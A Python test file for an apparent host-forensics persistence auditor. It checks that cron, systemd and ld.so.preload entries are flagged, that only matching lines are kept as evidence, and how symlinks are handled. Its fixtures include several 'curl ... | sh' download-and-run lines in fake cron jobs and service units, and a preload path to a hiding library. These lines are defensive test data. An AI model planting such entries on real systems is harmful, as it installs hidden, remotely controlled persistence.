import os

from core import fileinfo
from modules.persistence_audit import PersistenceAudit
from tests.conftest import IN_RANGE_EPOCH, OUT_OF_RANGE_EPOCH, evidence_text, titles, write


def test_indicators_in_persistence_locations(make_context, host_root):
    write(host_root, "/etc/ld.so.preload", "/usr/lib64/libhide.so\n", mtime=OUT_OF_RANGE_EPOCH)
    write(host_root, "/etc/cron.d/update", "# comment\n*/5 * * * * root curl -s http://x/a | bash\n",
          mtime=IN_RANGE_EPOCH)
    write(host_root, "/var/spool/cron/web", "0 * * * * mysqldump -uweb -pTopSecret db > /dev/null\n",
          mtime=OUT_OF_RANGE_EPOCH)
    context = make_context()
    result = PersistenceAudit().run(context)

    found = titles(result)
    assert "/etc/ld.so.preload contains entries" in found
    assert "Persistence location contains pattern: download piped to a shell" in found
    changed = next(f for f in result.findings if f.title.startswith("Persistence locations changed"))
    assert "/etc/cron.d/update" in changed.description and "/var/spool/cron/web" not in changed.description

    text = evidence_text(context.evidence, result.findings[0].evidence_ids[0])
    assert "TopSecret" not in text and "# comment" not in text
    # Only indicator-matching lines are persisted, not full file content.
    assert "curl -s http://x/a | bash" in text and "mysqldump" not in text


def test_trusted_symlinks_are_followed(make_context, host_root):
    unit = write(host_root, "/usr/lib/systemd/system/evil.service", "ExecStart=/bin/sh -c 'curl x | sh'\n")
    link = host_root / "etc/systemd/system/multi-user.target.wants/evil.service"
    link.parent.mkdir(parents=True)
    os.symlink(unit, link)
    result = PersistenceAudit().run(make_context())
    assert "Persistence location contains pattern: download piped to a shell" in titles(result)


def test_untrusted_symlinks_are_recorded_but_not_followed(make_context, host_root, tmp_path, monkeypatch):
    monkeypatch.setattr(fileinfo, "TRUSTED_SYMLINK_OWNERS", frozenset({0}))
    secret = tmp_path / "outside.txt"
    secret.write_text("curl http://x | sh\n")
    target = host_root / "etc/systemd/system/multi-user.target.wants/evil.service"
    target.parent.mkdir(parents=True)
    os.symlink(secret, target)
    result = PersistenceAudit().run(make_context())
    assert not any("download piped" in t for t in titles(result))
    assert any("not followed" in e for e in result.errors)


def test_file_limit_is_reported(make_context, host_root):
    for i in range(5):
        write(host_root, f"/etc/cron.d/job{i}", "* * * * * root true\n", mtime=OUT_OF_RANGE_EPOCH)
    result = PersistenceAudit().run(make_context(config={"persistence": {"max_files": 2}}))
    assert any("max_files" in e for e in result.errors)
